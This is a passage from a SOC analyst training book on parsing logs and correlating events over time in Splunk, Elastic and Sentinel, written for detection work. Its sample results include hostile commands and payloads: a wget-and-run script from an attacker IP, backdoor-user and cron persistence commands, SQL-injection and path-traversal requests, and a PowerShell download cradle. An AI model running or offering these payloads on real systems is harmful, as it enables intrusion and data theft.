| rex "sudo:\s+(?<sudo_user>\S+) : TTY=\S+ ; PWD=(?<pwd>\S+) ; USER=(?<run_as>\S+) ; COMMAND=(?<cmd>.+)$"
| table _time host sudo_user run_as cmd
| sort _time
```

* `rex` reads `_raw` by default. Use `field=X` to read another field.
* `(?<name>...)` = named group → new field.
* `rex mode=sed "s/old/new/g"` edits text instead of extracting.

**Elastic: `DISSECT`** (fixed delimiters, no regex, fast)

```esql
FROM novatech-linux
| WHERE process.name == "sudo"
| DISSECT message "%{sudo_user} : TTY=%{tty} ; PWD=%{pwd} ; USER=%{run_as} ; COMMAND=%{cmd}"
| KEEP @timestamp, host.name, sudo_user, run_as, cmd
| SORT @timestamp
```

The same with **`GROK`** (regex patterns, more flexible):

```esql
| GROK message "%{USERNAME:sudo_user} : TTY=%{NOTSPACE} ; PWD=%{NOTSPACE:pwd} ; USER=%{USERNAME:run_as} ; COMMAND=%{GREEDYDATA:cmd}"
```

**Sentinel: `parse`** (template) or **`extract`** (regex)

```kql
Syslog
| where ProcessName == "sudo"
| parse SyslogMessage with SudoUser " : TTY=" Tty " ; PWD=" Pwd " ; USER=" RunAs " ; COMMAND=" Cmd
| project TimeGenerated, Computer, SudoUser, RunAs, Cmd
| sort by TimeGenerated asc
```

```kql
// regex alternative, one field at a time
| extend Cmd = extract(@"COMMAND=(.+)$", 1, SyslogMessage)
```

**Result** (filter on `sudo_user = deploy`):

| Time (UTC) | Host | User | As | Command |
|-----------|------|------|----|---------|
| 03-11 02:26:10 | web-prod-01 | deploy | root | `/usr/bin/wget http://192.0.2.50/x.sh -O /tmp/x.sh` |
| 03-11 02:26:25 | web-prod-01 | deploy | root | `/bin/bash /tmp/x.sh` |
| 03-11 02:27:02 | web-prod-01 | deploy | root | `/usr/sbin/useradd -m -s /bin/bash sysupdate` |
| 03-11 02:27:30 | web-prod-01 | deploy | root | `/usr/sbin/usermod -aG sudo sysupdate` |
| 03-11 02:28:05 | web-prod-01 | deploy | root | `/usr/bin/crontab /tmp/cron.txt` |

Download → execute → backdoor user → give it sudo → cron persistence. All 12 of `rahul.verma`'s sudo commands are routine (`systemctl`, `apt update`, `df -h`).

### `parse` vs `extract` vs `rex`: when to use which

| | Best for | Watch out |
|-|---------|-----------|
| KQL `parse ... with` | Fixed text layouts. Very readable | If the text doesn't match, the columns are empty. `*` skips a part. Typed columns: `Port:int` |
| KQL `parse kind=regex` | Regex with several groups | `parse kind=regex flags=i Msg with @"for (?:invalid user )?" User:string " from " IP:string` |
| KQL `extract()` | One value by regex | Returns a string. Add `typeof(int)` as the 4th argument for typed output |
| KQL `extract_all()` | Every match → array | `extract_all(@"(\d+\.\d+\.\d+\.\d+)", Msg)` |
| SPL `rex` | Everything | `max_match=0` for all matches (multivalue) |
| ES\|QL `DISSECT` | Fixed delimiters | No regex, fastest |
| ES\|QL `GROK` | Variable formats | Uses grok patterns (`%{IP}`, `%{NUMBER}`, `%{GREEDYDATA}`) plus custom `(?<name>regex)` |

---

## 9.2 URL decoding and SQL-injection hunting

Attack strings in URLs are **encoded** (`'` → `%27`, space → `%20`). Decode them before you match on them, or match on the encoded form.

**Question: which requests contain SQL-injection patterns, and did any succeed?**

**Splunk**

```spl
index=web sourcetype=access_combined
| eval uri_dec = urldecode(uri)
| regex uri_dec="(?i)(union\s+select|'|\bor\s+\d+=\d+|sleep\(|waitfor\s+delay|extractvalue|order\s+by|\band\s+\d+=\d+)"
| stats count values(status) AS statuses BY clientip useragent
```

**Elastic (ES|QL)**: Lucene regex is limited, so use `LIKE` on the lower-cased **encoded** URL:

```esql
FROM novatech-web
| EVAL u = TO_LOWER(url.original)
| WHERE u LIKE "*%27*" OR u LIKE "*union%20select*" OR u LIKE "*sleep(*"
     OR u LIKE "*waitfor*" OR u LIKE "*order%20by*" OR u LIKE "*%20and%20?=*"
| STATS hits = COUNT(*), statuses = VALUES(http.response.status_code) BY source.ip, user_agent.original
```

Kibana KQL (Discover): `url.original : (*%27* or *UNION%20SELECT* or *SLEEP* or *WAITFOR*)`. Wildcards on keyword fields are **case-sensitive**.

**Sentinel (KQL)**

```kql
NginxAccess
| extend UriDecoded = url_decode(Uri)
| where UriDecoded matches regex @"(?i)(union\s+select|'|\bor\s+\d+=\d+|sleep\(|waitfor\s+delay|extractvalue|order\s+by|\band\s+\d+=\d+)"
| summarize Hits = count(), Statuses = make_set(Status) by ClientIP, UserAgent
```

**Result**

| Client | User agent | Hits | Statuses |
|--------|-----------|-----:|----------|
| 198.51.100.23 | sqlmap/1.8.2#stable (https://sqlmap.org) | 110 | 200, 500 |

A few of the decoded payloads (`table uri_dec`):

```
/products?id=1'
/products?id=1' OR '1'='1
/products?id=1 UNION SELECT username,password FROM users--
/products?id=1 AND SLEEP(5)
/products?id=1;WAITFOR DELAY '0:0:5'--
/products?id=1' AND extractvalue(1,concat(0x7e,version()))--
```

**Path traversal**: same idea, different pattern:

```spl
index=web sourcetype=access_combined
| eval uri_dec = urldecode(uri)
| where like(uri_dec, "%../%") OR like(uri_dec, "%..\\%")
| stats count BY status
```

```kql
NginxAccess
| where url_decode(Uri) has "../" or url_decode(Uri) contains @"..\"
| summarize count() by Status
```

```esql
FROM novatech-web
| WHERE url.original LIKE "*../*" OR TO_LOWER(url.original) LIKE "*..%2f*"
| STATS count = COUNT(*) BY http.response.status_code
```

| Status | count |
|--------|------:|
| 404 | 10 |
| 400 | 9 |
| **200** | **1** |

The one **200** is `/download?file=../../../etc/passwd` (2,847 bytes at 05:40:09). **The file was really served.** That turns "attempted" into "**successful** exploitation" and the severity goes up. Always check the response code and size.

> In SPL `like()`, `%` is the multi-character wildcard and `_` is a single character (SQL style). In the `search` command, `*` is the wildcard.

---

## 9.3 Regex filtering: processes in user-writable folders

Legitimate software usually runs from `C:\Program Files` or `C:\Windows`. Malware often runs from **AppData, Temp, Downloads, or C:\Users\Public**.

```spl
index=windows sourcetype=novatech:sysmon EventID=1
| regex Image="(?i)\\\\(AppData|Users\\\\Public|Temp)\\\\"
| stats count BY host Image
```

(Each backslash is escaped twice: once for the SPL string and once for the regex. `where match(Image, "(?i)appdata|users.public|temp")` avoids most of that.)

```esql
FROM novatech-sysmon
| WHERE event.code == "1"
  AND (TO_LOWER(process.executable) LIKE "*\\\\appdata\\\\*" OR TO_LOWER(process.executable) LIKE "*\\\\users\\\\public\\\\*"
       OR TO_LOWER(process.executable) LIKE "*\\\\temp\\\\*")
| STATS count = COUNT(*) BY host.name, process.executable
```

Kibana KQL: `event.code : "1" and process.executable : (*AppData* or *Public* or *Temp*)`.

```kql
Sysmon_CL
| where EventID == 1
| where Image matches regex @"(?i)\\(AppData|Users\\Public|Temp)\\"
| summarize count() by Computer, Image
```

> KQL **verbatim strings** `@"..."` treat backslashes literally, which is very useful for Windows paths and regex. Without `@`, every `\` must be doubled.

| Host | Image | count |
|------|-------|------:|
| WS-ANITA | `C:\Users\Public\PsExec.exe` | 1 |
| WS-ANITA | `C:\Users\anita.sharma\AppData\Roaming\svchost-upd.exe` | 1 |
| WS-KARAN | `C:\Users\karan.mehta\AppData\Local\Programs\Microsoft VS Code\Code.exe` | 2 |

VS Code installs per-user into AppData, so it is a **known false positive** and should go on an **allow-list**. A process named **svchost** running from AppData is a big red flag: the real `svchost.exe` only lives in `C:\Windows\System32`. This trick is **masquerading** (T1036.005).

---

## 9.4 String functions: finding DNS tunnelling

DNS tunnelling hides data in **long, random sub-domains** of one attacker domain. To find it, compute **query length** and group by the **registered domain** (the last two labels).

**Splunk**

```spl
index=network sourcetype=novatech:dns
| eval parts = split(query, ".")
| eval reg_domain = mvjoin(mvindex(parts, -2, -1), ".")
| eval qlen = len(query)
| stats count AS queries dc(query) AS unique_names avg(qlen) AS avg_len max(qlen) AS max_len BY reg_domain
| eval avg_len = round(avg_len, 1)
| sort - avg_len | head 5
```

* `split()` makes a **multivalue** field. `mvindex(mv, -2, -1)` takes the last two values. `mvjoin()` glues them back together.
* (The simple "last two labels" rule is wrong for `co.in` / `co.uk`. Real deployments use a public-suffix list, for example Splunk's URL Toolbox app `ut_parse` or the Elastic `registered_domain` processor.)

**Elastic (ES|QL)**: our ingest already filled `dns.question.registered_domain`. Doing it by hand:

```esql
FROM novatech-dns
| EVAL parts = SPLIT(dns.question.name, ".")
| EVAL reg_domain = MV_CONCAT(MV_SLICE(parts, -2, -1), ".")
| EVAL qlen = LENGTH(dns.question.name)
| STATS queries = COUNT(*), unique_names = COUNT_DISTINCT(dns.question.name),
        avg_len = AVG(qlen), max_len = MAX(qlen) BY reg_domain
| EVAL avg_len = ROUND(avg_len, 1)
| SORT avg_len DESC
| LIMIT 5
```

**Sentinel (KQL)**

```kql
DnsEvents
| extend Parts = split(Name, ".")
| extend RegDomain = strcat_array(array_slice(Parts, -2, -1), ".")
| extend QLen = strlen(Name)
| summarize Queries = count(), UniqueNames = dcount(Name), AvgLen = round(avg(QLen), 1), MaxLen = max(QLen) by RegDomain
| top 5 by AvgLen
```

**Result**

| Registered domain | Queries | Unique names | Avg length | Max length |
|-------------------|--------:|-------------:|-----------:|-----------:|
| **cloudsync-dns.net** | 300 | **300** | **67.2** | 76 |
| indiatimes.com | 75 | 1 | 27.0 | 27 |
| microsoftonline.com | 80 | 1 | 25.0 | 25 |
| office365.com | 87 | 1 | 21.0 | 21 |
| googleapis.com | 96 | 1 | 21.0 | 21 |

Normal domains: many queries for **one** name. Tunnel: **every query unique** (300/300) and very long. A good rule is "> 50 unique sub-domains of one domain, average length > 40". Add **entropy** (randomness) for extra confidence (URL Toolbox `ut_shannon` in Splunk, custom functions elsewhere).

---

## 9.5 Decoding base64 PowerShell

`powershell -enc <base64>` hides the real command. The encoding is **base64 of UTF-16LE text**.

**Step 1: extract the encoded part** (same idea in all three):

```spl
index=windows sourcetype=novatech:winsec EventID=4688 CommandLine="*-enc*"
| rex field=CommandLine "(?i)-e(nc|ncodedcommand)?\s+(?<enc>[A-Za-z0-9+/=]{20,})"
| table _time host CommandLine enc
```

```esql
FROM novatech-windows
| WHERE event.code == "4688" AND process.command_line LIKE "*-enc *"
| GROK process.command_line "%{DATA}-enc %{NOTSPACE:enc}"
| EVAL decoded = FROM_BASE64(enc)
| KEEP @timestamp, host.name, enc, decoded
```

```kql
SecurityEvent
| where EventID == 4688 and CommandLine has_any ("-enc", "-encodedcommand", "-e ")
| extend Enc = extract(@"(?i)-e(?:nc|ncodedcommand)?\s+([A-Za-z0-9+/=]{20,})", 1, CommandLine)
| extend Decoded = replace_regex(base64_decode_tostring(Enc), @"\x00", "")
| project TimeGenerated, Computer, SubjectUserName, Decoded
```

**Step 2: decode.**

* **KQL:** `base64_decode_tostring()` gives `I\0E\0X\0...` because UTF-16LE puts a zero byte after each ASCII character. `replace_regex(..., @"\x00", "")` removes the zeros.
* **ES|QL:** `FROM_BASE64()` decodes (the zero bytes show up as gaps or odd characters).
* **Splunk:** core SPL has no base64 function. Analysts install an app such as **DECRYPT2** (`| decrypt field=enc atob emit('decoded')`) or paste the blob into **CyberChef** ("From Base64" → "Decode text: UTF-16LE"). That is a perfectly good interview answer.

**Decoded result:**

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-svc.com/a.ps1')
```

`IEX` (Invoke-Expression) + `DownloadString` = **download and run in memory** (a "download cradle"). New IOC: `cdn-update-svc.com`. Your next searches are the DNS logs (who else resolved it?) and the firewall logs (what IP did it go to?).

---

## 9.6 Nested JSON: where did each user sign in from?

`SigninLogs` has nested objects (`LocationDetails.city`, `LocationDetails.geoCoordinates.latitude`).

**Splunk**: `KV_MODE=json` already created dotted fields. `spath` does it explicitly, or for a sub-path:

```spl
index=cloud sourcetype=novatech:signin ResultType=0
| spath path=LocationDetails.city output=city
| spath path=LocationDetails.countryOrRegion output=country
| stats values(city) AS cities dc(country) AS countries BY UserPrincipalName
```

**Elastic**: nested JSON is already object fields (`source.geo.city_name`). ES|QL just uses them:

```esql
FROM novatech-signin
| WHERE event.outcome == "success"
| STATS cities = VALUES(source.geo.city_name), countries = COUNT_DISTINCT(source.geo.country_iso_code) BY user.name
```

**Sentinel**: `LocationDetails` is a **dynamic** column. Use dot notation and cast with `tostring()`/`toreal()`:

```kql
SigninLogs
| where ResultType == "0"
| extend City = tostring(LocationDetails.city), Country = tostring(LocationDetails.countryOrRegion)
| summarize Cities = make_set(City), Countries = dcount(Country) by UserPrincipalName
```

| User | Cities | Countries |
|------|--------|----------:|
| admin.it@ | Bengaluru | 1 |
| **anita.sharma@** | **Bengaluru, Amsterdam** | **2** |
| karan.mehta@ | Bengaluru, Mumbai | 1 |
| priya.nair@ | Bengaluru | 1 |
| rahul.verma@ | Bengaluru | 1 |
| sneha.iyer@ | Bengaluru | 1 |

Karan's Mumbai login is a normal mobile login inside India. Anita's **Amsterdam** login needs a closer look (Chapter 10 shows it is physically impossible).

**More dynamic-type tools in KQL:**

```kql
| extend Loc = parse_json(LocationDetailsAsString)   // when JSON arrives as a string
| evaluate bag_unpack(DeviceDetail)                   // every key becomes a column
| mv-expand Item = SomeArray                          // one row per array element
| extend Keys = bag_keys(DeviceDetail)
```

---

## 9.7 Multivalue fields: lists inside one field

**Question: which source touched the most distinct ports (port scan)?**

```spl
index=network sourcetype=novatech:fw
| stats values(dst_port) AS ports BY src_ip
| eval port_count = mvcount(ports)
| sort - port_count | head 3
| eval sample = mvjoin(mvindex(ports, 0, 9), ",")
| table src_ip port_count sample
```

```esql
FROM novatech-firewall
| STATS ports = VALUES(destination.port) BY source.ip
| EVAL port_count = MV_COUNT(ports)
| SORT port_count DESC
| LIMIT 3
| KEEP source.ip, port_count
```

```kql
CommonSecurityLog
| summarize Ports = make_set(DestinationPort) by SourceIP
| extend PortCount = array_length(Ports)
| top 3 by PortCount
| project SourceIP, PortCount, Sample = array_slice(Ports, 0, 9)
```

| Source | Distinct ports |
|--------|---------------:|
| **198.51.100.150** | **401** |
| 10.10.2.21 | 3 |
| 10.10.2.25 | 2 |

(Simpler: `dc(dst_port)` / `dcount()` / `COUNT_DISTINCT()`. The multivalue version also gives you the actual list for the ticket.)

**Expanding** a multivalue into rows, for example the privileges in event 4672:

```spl
index=windows EventID=4672 | makemv delim=" " PrivilegeList | mvexpand PrivilegeList | stats count BY PrivilegeList
```

```kql
SecurityEvent | where EventID == 4672 | mv-expand Priv = split(PrivilegeList, " ") to typeof(string) | summarize count() by Priv
```

```esql
FROM novatech-windows | WHERE event.code == "4672"
| EVAL priv = SPLIT(winlog.event_data.PrivilegeList, " ") | MV_EXPAND priv | STATS count = COUNT(*) BY priv
```

---

## 9.8 XML inside a field (Windows `Event` table)

In Sentinel, many Windows logs (System, Sysmon) arrive in the `Event` table with an XML `EventData` column:

```kql
Event
| where EventID == 7045
| extend X = parse_xml(EventData)
| mv-apply D = X.EventData.Data on (
    summarize Bag = make_bag(bag_pack(tostring(D["@Name"]), tostring(D["#text"])))
  )
| evaluate bag_unpack(Bag)
| project TimeGenerated, Computer, ServiceName, ImagePath, AccountName
```

| TimeGenerated | Computer | ServiceName | ImagePath | AccountName |
|---------------|----------|-------------|-----------|-------------|
| 2026-03-11 10:30:07 | WIN-FS01 | PSEXESVC | %SystemRoot%\PSEXESVC.exe | LocalSystem |

`PSEXESVC` is the service that **PsExec** installs on the target. That is the lateral-movement proof on the receiving side. (In Splunk, XML events can be parsed with `| spath` or `| xmlkv`. In Elastic, Winlogbeat/Agent already turns XML into `winlog.event_data.*` fields.)

---

## 9.9 Practice

1. Extract the user name and source IP from every `Invalid user` line and count by IP.
2. Find every DNS query longer than 50 characters. *(300, all from 10.10.2.21)*
3. From Sysmon EventID 1, build a `process_name` field from `Image` (text after the last `\`) and list the rarest 5.
4. Decode the URL `/download?file=..%2f..%2f..%2fetc%2fpasswd`. How many requests used `%2f`-encoded traversal?
5. Split `Account` (`NOVATECH\anita.sharma`) into domain and user in each language.

### Remember it

```
Extract   SPL  | rex "user=(?<user>\S+)"         ES|QL | GROK msg "user=%{NOTSPACE:user}"
          KQL  | extend user = extract(@"user=(\S+)", 1, msg)   or   | parse msg with * "user=" user " " *
Template  ES|QL | DISSECT msg "%{a} : %{b}"      KQL  | parse msg with a " : " b
Decode    SPL urldecode()       KQL url_decode(), base64_decode_tostring()     ES|QL FROM_BASE64()
JSON      SPL spath / KV_MODE   KQL tostring(col.key), parse_json(), bag_unpack  ES|QL fields already exist
Lists     SPL split/mvindex/mvcount/mvexpand   ES|QL SPLIT/MV_SLICE/MV_COUNT/MV_EXPAND   KQL split/array_slice/array_length/mv-expand
```


<div style="page-break-before: always"></div>

# Chapter 10 — Time, Order and Sequences

Attacks are **stories in time**: failures *then* success, Word *then* PowerShell *then* network, a connection *every 60 seconds*, a login in Bengaluru *then* Amsterdam 53 minutes later. This chapter teaches time functions and the techniques that compare an event with the events **before** it.

---

## 10.1 Time functions cheat table

| Need | SPL | ES\|QL | KQL (Kusto) |
|------|-----|-------|-------------|
| Event time field | `_time` (epoch seconds) | `@timestamp` | `TimeGenerated` (datetime) |
| Now | `now()` | `NOW()` | `now()` |
| Relative | `relative_time(now(), "-1d@d")` | `NOW() - 1 day` | `ago(1d)`, `startofday(ago(1d))` |
| Format to text | `strftime(_time, "%Y-%m-%d %H:%M")` | `DATE_FORMAT("yyyy-MM-dd HH:mm", @timestamp)` | `format_datetime(TimeGenerated, "yyyy-MM-dd HH:mm")` |
| Parse text → time | `strptime(s, "%d/%m/%Y")` | `DATE_PARSE("dd/MM/yyyy", s)` | `todatetime(s)` |
| Hour of day | `strftime(_time, "%H")` / `date_hour` | `DATE_EXTRACT("hour_of_day", @timestamp)` | `hourofday(TimeGenerated)` |
| Day of week | `strftime(_time, "%A")` | `DATE_FORMAT("EEEE", @timestamp)` | `dayofweek(TimeGenerated)` (a timespan: 0d = Sunday) |
| Round down | `bin _time span=1h` | `DATE_TRUNC(1 hour, @timestamp)` / `BUCKET()` | `bin(TimeGenerated, 1h)` / `startofday()` |
| Difference | `_time - other` (seconds) | `DATE_DIFF("second", a, b)` | `datetime_diff("second", b, a)` or `(b - a) / 1s` |
| Add | `_time + 3600` | `@timestamp + 1 hour` | `TimeGenerated + 1h`, `datetime_add("hour", 1, t)` |
| UTC → IST | `strftime(_time + 19800, ...)` (or user TZ preference) | `@timestamp + 5 hours + 30 minutes` | `datetime_utc_to_local(TimeGenerated, "Asia/Kolkata")` |
| Epoch → time | already epoch | `TO_DATETIME(epoch_ms)` | `unixtime_seconds_todatetime(x)` |

> **Time zones:** Splunk stores `_time` as UTC epoch and **displays** it in each user's preferred time zone (Settings → Preferences). Elastic stores UTC and Kibana displays in the browser's time zone (Advanced settings `dateFormat:tz`). Sentinel stores UTC and the portal can display local time, but **KQL results are UTC**. When writing a ticket, always state the time zone.

---

## 10.2 Time-of-day filters: logins outside business hours

**Question: successful SSH logins outside 09:00–19:30 IST (03:30–14:00 UTC).**

```spl
index=linux sourcetype=linux_secure ssh_result=Accepted
| eval hour = tonumber(strftime(_time, "%H"))        ``` %H uses your display time zone; set it to UTC ```
| where hour < 3 OR hour >= 14
| eval ist = strftime(_time + 19800, "%Y-%m-%d %H:%M:%S IST")
| table _time ist host user src auth_method
```

```esql
FROM novatech-linux
| WHERE system.auth.ssh.event == "Accepted"
| EVAL hour = DATE_EXTRACT("hour_of_day", @timestamp)
| WHERE hour < 3 OR hour >= 14
| EVAL ist = DATE_FORMAT("yyyy-MM-dd HH:mm:ss", @timestamp + 5 hours + 30 minutes)
| KEEP @timestamp, ist, host.name, user.name, source.ip, system.auth.ssh.method
```

```kql
SshAuth
| where SshResult == "Accepted"
| where hourofday(TimeGenerated) < 3 or hourofday(TimeGenerated) >= 14
| extend IST = datetime_utc_to_local(TimeGenerated, "Asia/Kolkata")
| project TimeGenerated, IST, Computer, User, SrcIP, AuthMethod
```

| UTC | IST | Host | User | From | Method |
|-----|-----|------|------|------|--------|
| 2026-03-11 02:24:51 | 2026-03-11 07:54:51 | web-prod-01 | deploy | 198.51.100.77 | **password** |

One row, and three things are wrong with it: the time is unusual, the login came from the internet, and it used **password** auth where admins use public keys.

---

## 10.3 First seen: something new on a host

"New" is a strong hunting signal (the idea behind Elastic's *New Terms* rules and Splunk ES "first seen" searches).

**Question: which processes ran on a host for the first time on Day 2?**

```spl
index=windows sourcetype=novatech:winsec EventID=4688
| eval process = mvindex(split(NewProcessName, "\\"), -1)
| stats min(_time) AS first_seen BY host process
| where first_seen >= strptime("2026-03-11 00:00:00", "%Y-%m-%d %H:%M:%S")
| convert ctime(first_seen)
| sort first_seen
```

```esql
FROM novatech-windows
| WHERE event.code == "4688"
| STATS first_seen = MIN(@timestamp) BY host.name, process.name
| WHERE first_seen >= TO_DATETIME("2026-03-11T00:00:00Z")
| SORT first_seen
```

```kql
SecurityEvent
| where EventID == 4688
| summarize FirstSeen = min(TimeGenerated) by Computer, Process
| where FirstSeen >= datetime(2026-03-11)
| sort by FirstSeen asc
```

**Result: 21 host+process pairs.**

* 7 are **benign** (for example, Sneha simply didn't open Outlook on Day 1, and Karan opened Excel and Notepad for the first time).
* 14 are the attack: on WS-ANITA, WINWORD, powershell, **svchost-upd.exe**, cmd, whoami, net, nltest, ipconfig, systeminfo, **rundll32**, **PsExec** and **schtasks**. On WIN-FS01, cmd and powershell.

**Lesson:** "first seen" alone is noisy with a short baseline (here only 1 day). Real rules use **14–30 days of history** and combine it with **rarity across hosts** (how many hosts ever ran this?) and **suspicious paths/names**.

---

## 10.4 Comparing each event with the previous one: beaconing

Malware "phones home" on a timer (for example, every 60 s ± a few seconds of random **jitter**). Humans browse irregularly. So: **for each src → dst pair, measure the gaps between connections. Many connections with very regular gaps = beacon.**

**Splunk: `streamstats`** (a running calculation in event order):

```spl
index=network sourcetype=novatech:fw action=allow
| sort 0 _time
| streamstats current=f last(_time) AS prev_time BY src_ip dst_ip dst_port
| eval gap = _time - prev_time
| stats count AS conns avg(gap) AS avg_gap stdev(gap) AS std_gap BY src_ip dst_ip dst_port
| where conns >= 20
| eval jitter = round(std_gap / avg_gap, 3), avg_gap = round(avg_gap, 1), std_gap = round(std_gap, 2)
| where jitter < 0.1
| sort jitter
```

* `sort 0 _time`: oldest first (`0` = no row limit, otherwise sort stops at 10,000).
* `streamstats current=f last(_time) AS prev_time BY ...`: for each event, the time of the **previous** event of the same pair.
* `jitter` = standard deviation ÷ mean (coefficient of variation). Close to 0 = machine-like regularity.

**Sentinel: `prev()`** on serialized (sorted) rows:

```kql
CommonSecurityLog
| where DeviceAction == "allow"
| sort by SourceIP asc, DestinationIP asc, DestinationPort asc, TimeGenerated asc
| extend Gap = iff(SourceIP == prev(SourceIP) and DestinationIP == prev(DestinationIP)
                   and DestinationPort == prev(DestinationPort),
                   datetime_diff("second", TimeGenerated, prev(TimeGenerated)), long(null))
| summarize Conns = count(), AvgGap = round(avg(Gap), 1), StdGap = round(stdev(Gap), 2)
            by SourceIP, DestinationIP, DestinationPort
| where Conns >= 20
| extend Jitter = round(StdGap / AvgGap, 3)
| where Jitter < 0.1
```

`prev(col)` / `next(col)` only work on **serialized** rows. `sort`, `serialize` and `top` serialize the output.

**Elastic: ES|QL has no "previous row" function.** You can still compute the **average** gap per pair (span ÷ (count − 1)), but not the standard deviation of gaps:

```esql
FROM novatech-firewall
| WHERE event.action == "allow"
| STATS conns = COUNT(*), first = MIN(@timestamp), last = MAX(@timestamp)
        BY source.ip, destination.ip, destination.port
| WHERE conns >= 20
| EVAL avg_gap_s = ROUND(DATE_DIFF("second", first, last) * 1.0 / (conns - 1), 1)
| SORT avg_gap_s
```

For true jitter analysis in Elastic, use the **ML anomaly detection** jobs, a **transform**, or Elastic's prebuilt *Network Beaconing Identification* package. This is a known gap that is worth mentioning in interviews.

**Result (Splunk/KQL):**

| Source | Destination | Port | Conns | Avg gap (s) | Std (s) | Jitter |
|--------|-------------|-----:|------:|------------:|--------:|-------:|
| 198.51.100.77 | 203.0.113.10 | 22 | 40 | 22.0 | 0.00 | 0.000 |
| **10.10.2.21** | **192.0.2.50** | **443** | **165** | **60.0** | **2.78** | **0.046** |

* **10.10.2.21 → 192.0.2.50:443:** a classic C2 beacon. 165 connections at 60 s ± ~3 s for almost 3 hours.
* **198.51.100.77 → web:22:** perfectly regular too. That is the automated **SSH brute-force tool**. Periodicity catches any automation, so always check the direction and context.
* Normal browsing pairs (for example, 10.10.2.25 → 20.190.159.0) have jitter > 2. They are irregular, as humans are.

---

## 10.5 Grouping events into sessions: transaction / row_window_session

**Question: group failed SSH attempts into "attack sessions" per source (a new session starts after a 5-minute pause).**

```spl
index=linux sourcetype=linux_secure ssh_result=Failed
| transaction src maxpause=5m
| table src _time duration eventcount
| sort - eventcount
```

`transaction` creates one combined event per group with `duration` (seconds) and `eventcount`. Options: `maxspan`, `maxpause`, `startswith`, `endswith`.

> **Performance:** `transaction` is expensive (it runs on the search head and keeps state in memory). When you only need counts and times, `stats ... BY` is much faster: `stats count min(_time) max(_time) BY src`. Interviewers like this point.

```kql
SshAuth
| where SshResult == "Failed"
| sort by SrcIP asc, TimeGenerated asc
| extend SessionId = row_window_session(TimeGenerated, 1d, 5m, SrcIP != prev(SrcIP))
| summarize Attempts = count(), Start = min(TimeGenerated), End = max(TimeGenerated) by SrcIP, SessionId
| extend DurationMin = round((End - Start) / 1m, 1)
| sort by Attempts desc
```

`row_window_session(time, maxTotalSpan, maxGap, restartCondition)` returns the start time of each row's session.

```esql
// ES|QL: no session function. Fixed time buckets are the usual approximation:
FROM novatech-linux
| WHERE system.auth.ssh.event == "Failed"
| STATS attempts = COUNT(*), start = MIN(@timestamp), end = MAX(@timestamp) BY source.ip, window = BUCKET(@timestamp, 30 minutes)
| SORT attempts DESC
```

**Result (sessions):**

| Source | Attempts | Start (UTC) | Duration (min) |
|--------|---------:|-------------|---------------:|
| **198.51.100.77** | **120** | 03-11 02:10:07 | **14.3** |
| 198.51.100.11 | 8 | 03-10 15:37:23 | 0.5 |
| 198.51.100.180 | 6 | 03-10 18:58:37 | 0.3 |
| 198.51.100.180 | 6 | 03-11 11:46:55 | 0.4 |
| 198.51.100.45 | 7 | 03-11 20:53:05 | 0.5 |
| ... (4 more short scanner sessions) | 4–5 | | ≤ 0.3 |

---

## 10.6 A followed by B: failures then success

This is the most-asked correlation in SOC interviews: **"How would you detect a successful brute force?"**

**Splunk: the `stats` way (fast, preferred)**

```spl
index=linux sourcetype=linux_secure ssh_result=*
| stats count(eval(ssh_result="Failed")) AS failures
        count(eval(ssh_result="Accepted")) AS successes
        values(eval(if(ssh_result="Accepted", user, null()))) AS success_users
        min(eval(if(ssh_result="Accepted", _time, null()))) AS first_success BY src
| where failures >= 10 AND successes > 0
| convert ctime(first_success)
```

| src | failures | successes | success_users | first_success |
|-----|---------:|----------:|---------------|---------------|
| 198.51.100.77 | 120 | 2 | deploy, sysupdate | 03/11/2026 02:24:51 |

**Sentinel: summarise the failures, then `join` to the successes**

```kql
let Failures = SshAuth
    | where SshResult == "Failed"
    | summarize Failures = count(), LastFail = max(TimeGenerated) by SrcIP
    | where Failures >= 10;
let Successes = SshAuth
    | where SshResult == "Accepted"
    | project SuccessTime = TimeGenerated, SrcIP, User, Computer;
Failures
| join kind=inner Successes on SrcIP
| where SuccessTime between (LastFail - 1h .. LastFail + 2h)
| project SrcIP, Failures, LastFail, SuccessTime, User, Computer
```

| SrcIP | Failures | LastFail | SuccessTime | User |
|-------|---------:|----------|-------------|------|
| 198.51.100.77 | 120 | 02:24:26 | 02:24:51 | deploy |
| 198.51.100.77 | 120 | 02:24:26 | 04:02:13 | sysupdate |

(`let` names a sub-query so you can reuse it. Chapter 11 covers joins in depth.)

**Elastic: EQL sequences.** This is what EQL was built for. Open **Security → Timelines → Correlation** tab, or Dev Tools:

```eql
GET novatech-linux/_eql/search
{
  "query": """
    sequence by source.ip with maxspan=30m
      [ authentication where event.outcome == "failure" ] with runs=10
      [ authentication where event.outcome == "success" ]
  """
}
```

* `sequence by source.ip`: the events must share the same `source.ip`.
* `with maxspan=30m`: the whole sequence must fit in 30 minutes.
* `with runs=10`: the failure step must happen 10 times in a row.
* `authentication where ...`: the event category (`event.category`) plus a condition.

Result: one sequence for **198.51.100.77** (10 failures then `Accepted password for deploy` at 02:24:51). Turning this into an **EQL detection rule** is Chapter 13.

---

## 10.7 Process chains: Word → PowerShell → network

**EQL (Elastic)**: three steps on one host within 1 minute:

```eql
sequence by host.name with maxspan=1m
  [ process where process.name == "WINWORD.EXE" ]
  [ process where process.name == "powershell.exe" and process.parent.name == "WINWORD.EXE" ]
  [ network where process.name == "powershell.exe" ]
```

**KQL**: join step by step with time conditions:

```kql
let Word = Sysmon_CL | where EventID == 1 and Image endswith @"\WINWORD.EXE"
    | project Computer, WordTime = TimeGenerated;
let PS = Sysmon_CL | where EventID == 1 and Image endswith @"\powershell.exe" and ParentImage endswith @"\WINWORD.EXE"
    | project Computer, PSTime = TimeGenerated, CommandLine;
let Net = Sysmon_CL | where EventID == 3 and Image endswith @"\powershell.exe"
    | project Computer, NetTime = TimeGenerated, DestinationIp, DestinationPort;
Word
| join kind=inner PS on Computer
| where PSTime between (WordTime .. WordTime + 1m)
| join kind=inner Net on Computer
| where NetTime between (PSTime .. PSTime + 1m)
| project Computer, WordTime, PSTime, NetTime, DestinationIp, DestinationPort, CommandLine
```

**SPL**: label each step, then `transaction` (or `streamstats`):

```spl
index=windows sourcetype=novatech:sysmon (EventID=1 OR EventID=3)
| eval step = case(EventID=1 AND like(Image, "%\\WINWORD.EXE"), "1_word",
                   EventID=1 AND like(Image, "%\\powershell.exe") AND like(ParentImage, "%\\WINWORD.EXE"), "2_ps",
                   EventID=3 AND like(Image, "%\\powershell.exe"), "3_net")
| where isnotnull(step)
